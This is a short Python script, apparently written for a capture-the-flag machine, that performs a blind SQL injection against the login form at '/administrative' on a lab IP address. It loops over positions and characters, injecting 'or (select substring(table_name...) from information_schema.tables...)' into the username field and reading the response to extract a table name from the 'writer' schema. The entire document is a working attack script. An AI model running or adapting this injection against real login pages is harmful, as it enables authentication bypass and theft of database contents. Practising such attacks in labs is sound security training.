#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + "-_"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    table = ""

    p2 = log.progress("Table")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring(table_name, %d, 1)  from information_schema.tables where table_schema = 'writer' limit 2, 1)='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status(post_data['uname'])

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                table += character
                p2.status(table)
                break

if __name__ == '__main__':

    makeRequest()

